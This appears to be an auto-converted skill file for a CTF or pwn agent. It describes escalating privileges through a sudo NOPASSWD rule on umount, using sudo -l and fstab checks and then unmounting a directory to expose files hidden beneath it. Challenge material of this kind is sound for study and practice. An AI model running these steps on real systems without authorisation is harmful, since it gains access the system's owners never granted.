---
id: challenge-sudo-umount-privilege-escalation-dd03b4
name: sudo umount privilege escalation
description: If we can execute umount command as root, we can escalate to privilege.
category: pwn
triggers: [sudo umount privilege escalation, general, unknown, sudo, umount, privilege, escalation]
tools: []
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-29d43777210e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sudo umount privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-29d43777210e.json` (`TECH-4027381957938CDE`)
**Source validation:** `imported`

## When to use

- sudo umount privilege escalation
- general
- Unknown

## Steps

### 1. Investigation

If we can execute umount command as root, we can escalate to privilege.

```bash
sudo -l

(root) NOPASSWD: /bin/umount
```

### 2. Exploitation

In target machine, check what directory is mounted. Assume the /opt/example folder is mounted. If we unmount this folder, original files, that existed before the directory is mounted, may appear.

```bash
cat /etc/fstab
showmount -e localhost
```

### 3. Exploitation (command 2)

In target machine, check what directory is mounted. Assume the /opt/example folder is mounted. If we unmount this folder, original files, that existed before the directory is mounted, may appear.

```bash
sudo /bin/umount /opt/example
ls -al /opt/example
```

## Placeholders to review

`NOPASSWD`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
